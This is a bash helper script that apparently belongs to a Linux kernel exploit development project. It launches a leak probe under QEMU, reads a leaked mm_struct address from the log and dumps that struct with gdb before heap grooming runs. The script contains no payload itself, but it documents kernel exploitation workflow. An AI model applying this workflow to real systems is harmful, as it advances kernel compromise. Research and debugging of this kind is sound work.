#!/bin/bash
# Read the leaked mm immediately after the leak, before any grooming runs.
#
# If mmap (offset 0) is NULL here, the object is live and the earlier freelist
# reading was an artifact of reading it too late, after the leaker was killed.
set -u
cd "$(dirname "$0")/../.." || exit 1
NAME=earlymm
LOG=work/logs/$NAME.log
rm -f "$LOG"
QEMU_DEBUG=1 bash scripts/run-exploit.sh exploit/build/mm_reclaim_probe "$NAME" 600 \
    0xffffffc000000000,0xffffffc080000000 >work/logs/$NAME.out 2>&1 &
QP=$!
for i in $(seq 1 200); do
    grep -aq "holding 20s at mm=" "$LOG" 2>/dev/null && break
    kill -0 $QP 2>/dev/null || break
    sleep 2
done
MM=$(grep -a "MM_LEAKED=" "$LOG" | tail -1 | sed -n 's/.*MM_LEAKED=\(0x[0-9a-f]*\).*/\1/p')
echo "[early] mm=$MM"
grep -a "leaker pid" "$LOG"
if [ -z "$MM" ]; then echo "[early] no leak"; kill $QP 2>/dev/null; exit 1; fi
timeout 120 ./toolchain/aarch64--glibc--stable-2020.02-2/bin/aarch64-linux-gdb -q -batch \
    -ex "set \$mm=$MM" \
    -ex 'target remote :1247' \
    -ex 'printf "--- mm_struct right after the leak ---\n"' \
    -ex 'x/10gx $mm' \
    -ex 'detach' -ex 'quit' 2>&1 | tail -18
kill $QP 2>/dev/null
